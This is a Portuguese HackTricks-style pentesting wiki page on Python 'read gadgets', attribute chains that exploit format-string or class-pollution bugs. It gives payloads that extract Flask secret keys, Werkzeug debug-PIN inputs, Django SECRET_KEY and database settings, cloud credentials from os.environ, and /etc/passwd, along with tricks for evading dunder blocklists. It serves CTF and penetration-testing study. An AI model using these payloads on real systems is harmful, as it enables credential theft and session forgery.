# <span class="translation-source-anchor" id="python-internal-read-gadgets"></span>Gadgets para leitura interna do Python

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="basic-information"></span>Informações básicas

Diferentes vulnerabilidades, como [**strings de formato do Python**](bypass-python-sandboxes/index.html#python-format-string) ou [**poluição de classes**](class-pollution-pythons-prototype-pollution.md), podem permitir **ler dados internos do Python, mas não executar código**. Portanto, um pentester precisará aproveitar ao máximo essas permissões de leitura para **obter privilégios sensíveis e escalar a vulnerabilidade**.

### <span class="translation-source-anchor" id="flask---read-secret-key"></span>Flask — Ler chave secreta

A página principal de uma aplicação Flask provavelmente terá o objeto global **`app`** , no qual esse **segredo está configurado**.

```python
app = Flask(__name__, template_folder='templates')
app.secret_key = '(:secret:)'
```

Nesse caso, é possível acessar esse objeto usando qualquer gadget para **acessar objetos globais** da [**página sobre como contornar sandboxes do Python**](bypass-python-sandboxes/index.html).

No caso em que **a vulnerabilidade está em outro arquivo Python**, você precisa de um gadget para percorrer os arquivos até chegar ao principal e **acessar o objeto global `app.secret_key`** , podendo assim [**escalar privilégios** sabendo essa chave](../../network-services-pentesting/pentesting-web/flask.md#flask-unsign).

Um payload como este [descrito neste write-up](https://ctftime.org/writeup/36082):<sup>[[3]](#references)</sup>

```python
__init__.__globals__.__loader__.__init__.__globals__.sys.modules.__main__.app.secret_key
```

Use este payload para **ler `app.secret_key`**. Se a falha original também permitir escrita (por exemplo, por meio de poluição de classes), o mesmo caminho pode ser usado para substituí-la e assinar cookies do Flask com mais privilégios.

### <span class="translation-source-anchor" id="werkzeug---machine_id-and-node-uuid"></span>Werkzeug — machine_id e uuid do nó

[**Usando estes payloads deste write-up**](https://vozec.fr/writeups/tweedle-dum-dee/), você poderá acessar o **machine_id** e o **uuid** do nó, que são os **dados privados** necessários para [**gerar o PIN do Werkzeug**](../../network-services-pentesting/pentesting-web/werkzeug.md) e acessar o console do Python em `/console` se o **modo de depuração estiver ativado**:<sup>[[4]](#references)</sup>

```python
{ua.__class__.__init__.__globals__[t].sys.modules[werkzeug.debug]._machine_id}
{ua.__class__.__init__.__globals__[t].sys.modules[werkzeug.debug].uuid._node}
```

> [!WARNING]
> Observe que você pode obter o **caminho local do servidor para `app.py`** provocando algum **erro** na página da web, o que **revelará o caminho**.

Se a vulnerabilidade estiver em outro arquivo Python, confira a dica anterior sobre o Flask para acessar os objetos do arquivo Python principal.

### <span class="translation-source-anchor" id="django---secret_key-and-settings-module"></span>Django — SECRET_KEY e módulo de configurações

O objeto de configurações do Django é armazenado em cache em `sys.modules` assim que a aplicação é iniciada. Com apenas primitivas de leitura, você pode extrair a **`SECRET_KEY`**, chaves alternativas, credenciais do banco de dados ou salts de assinatura:

```python
# When DJANGO_SETTINGS_MODULE is set (usual case)
sys.modules[os.environ['DJANGO_SETTINGS_MODULE']].SECRET_KEY

# Through the global settings proxy
a = sys.modules['django.conf'].settings
(a.SECRET_KEY, a.SECRET_KEY_FALLBACKS, a.DATABASES, a.SIGNING_BACKEND,
 a.SESSION_ENGINE, a.SESSION_SERIALIZER)
```

Se o gadget vulnerável estiver em outro módulo, percorra primeiro as variáveis globais:

```python
__init__.__globals__['sys'].modules['django.conf'].settings.SECRET_KEY
```

`SECRET_KEY_FALLBACKS` são tão valiosas quanto a `SECRET_KEY` atual: elas ainda validam valores assinados antigos durante a rotação.<sup>[[1]](#references)</sup> Extraia também `SESSION_ENGINE` e `SESSION_SERIALIZER` para determinar rapidamente se o impacto se limita à falsificação de cookies ou se pode ser mais grave. Para obter detalhes sobre o impacto na web, consulte a [**página de pentesting do Django**](../../network-services-pentesting/pentesting-web/django.md).

### <span class="translation-source-anchor" id="module-loader-gadgets---read-source-code-and-files"></span>Gadgets de carregamento de módulos — leitura de código-fonte e arquivos

Os módulos Python carregados geralmente mantêm um `__loader__`. Carregadores baseados em arquivos costumam expor `get_source()` e `get_data()`, que são **primitivas somente de leitura** perfeitas quando você já consegue acessar um objeto de módulo, mas não `open()`:

```python
m = __init__.__globals__['sys'].modules['__main__']
m.__loader__.get_source(m.__name__)   # source of app.py / __main__
m.__loader__.get_data(m.__file__)     # raw bytes of the same file
```

Isto é muito útil para despejar **módulos de configuração, blueprints, arquivos auxiliares ou rotas ocultas** e recuperar chaves de API, DSNs, caminhos de flags ou pontos de entrada adicionais para gadgets.

Se você só tiver a enumeração de subclasses, pesquise o carregador pelo nome em vez de codificar um índice:

```python
# unbound call: first argument acts as a dummy self
[c for c in object.__subclasses__() if c.__name__ == 'FileLoader'][0].get_data('.', '/etc/passwd')
```

### <span class="translation-source-anchor" id="generator--coroutine-frame-globals"></span>Globais de frames de geradores/corrotinas

Se você conseguir criar ou acessar um objeto gerador/corrotina, o frame dele pode vazar globais **sem precisar de nenhum gadget de função `__globals__`**. Isso é útil contra filtros que bloqueiam apenas nomes dunder e se esquecem de atributos de frame como `gi_frame`, `ag_frame`, `cr_frame` ou `f_globals`:

```python
(_ for _ in ()).gi_frame.f_globals['__builtins__']
(_ for _ in ()).gi_frame.f_globals['sys'].modules['os'].environ
```

Quando tiver acesso às globais do frame, prossiga exatamente como nos outros gadgets (`sys.modules`, objetos de configurações, `os.environ` etc.). Escapes de sandbox recentes continuam redescobrindo isso porque `gi_frame` e `f_globals` não são atributos dunder e muitas vezes passam por listas de bloqueio ingênuas.

### <span class="translation-source-anchor" id="environment-variables--cloud-creds-via-loaded-modules"></span>Variáveis de ambiente / credenciais de nuvem por meio de módulos carregados

Muitos ambientes restritos ainda importam `os` ou `sys` em algum lugar. Você pode abusar de qualquer função acessível `__init__.__globals__` para chegar ao módulo `os` já importado e despejar **variáveis de ambiente** que contenham tokens de API, chaves de nuvem ou flags:

```python
# Classic os._wrap_close subclass index may change per version
cls = [c for c in object.__subclasses__() if 'os._wrap_close' in str(c)][0]
cls.__init__.__globals__['os'].environ['AWS_SECRET_ACCESS_KEY']
```

Se o índice de subclasses estiver filtrado, use carregadores:

```python
__loader__.__init__.__globals__['sys'].modules['os'].environ['FLAG']
```

As variáveis de ambiente são frequentemente os únicos segredos necessários para passar da leitura ao comprometimento total (chaves de IAM da nuvem, URLs de banco de dados, chaves de assinatura etc.).

### <span class="translation-source-anchor" id="django-unicorn-class-pollution-cve-2025-24370"></span>Poluição de classe no Django-Unicorn (CVE-2025-24370)

`django-unicorn` ([**GHSA-g9wf-5777-gq43**](https://github.com/adamghill/django-unicorn/security/advisories/GHSA-g9wf-5777-gq43), versões afetadas `<0.61.0`) permitia **poluição de classe** por meio de requisições de componentes especialmente elaboradas. Um caminho de propriedade como `__init__.__globals__` podia acessar as globais do módulo do componente e os módulos importados; o comunicado demonstra a sobrescrita de `SECRET_KEY` do Django e de valores em `os.environ`, em vez de uma exploração somente de leitura.<sup>[[5]](#references)</sup> Se um bug separado permitir acesso de leitura ao mesmo grafo de objetos, essas globais poderão expor configurações e credenciais sem exigir execução de código.

### <span class="translation-source-anchor" id="gadget-collections-for-chaining"></span>Coleções de gadgets para encadeamento

Pesquisas recentes de CTFs e pyjails mostram cadeias confiáveis de leitura construídas apenas com acesso a atributos e enumeração de subclasses. Listas mantidas pela comunidade, como [**pyjailbreaker**](https://github.com/jailctf/pyjailbreaker), catalogam centenas de gadgets mínimos que você pode combinar para percorrer objetos até `__globals__`, `sys.modules` e, por fim, dados sensíveis.<sup>[[2]](#references)</sup> Prefira **buscas por atributo/nome** a índices brutos de subclasses, porque a posição de `os._wrap_close`, `FileLoader`, `warnings.catch_warnings`, etc. muda entre versões do Python e conforme as bibliotecas adicionais importadas.

## <span class="translation-source-anchor" id="references"></span>Referências

- [1] [Documentação de assinatura criptográfica do Django](https://docs.djangoproject.com/en/6.0/topics/signing/)
- [2] [pyjailbreaker – Wiki de gadgets para sandbox do Python](https://github.com/jailctf/pyjailbreaker)
- [3] [CTFtime.org / idekCTF 2022 / gerenciador de tarefas / solução](https://ctftime.org/writeup/36082)
- [4] [Tweedle Dum & Dee – solução do FCSC 2023](https://vozec.fr/writeups/tweedle-dum-dee/)
- [5] [Vulnerabilidade de poluição de classe no Django-Unicorn, que leva a RCE, XSS, DoS e desvio de autenticação (GHSA-g9wf-5777-gq43)](https://github.com/adamghill/django-unicorn/security/advisories/GHSA-g9wf-5777-gq43)

{{#include ../../banners/hacktricks-training.md}}
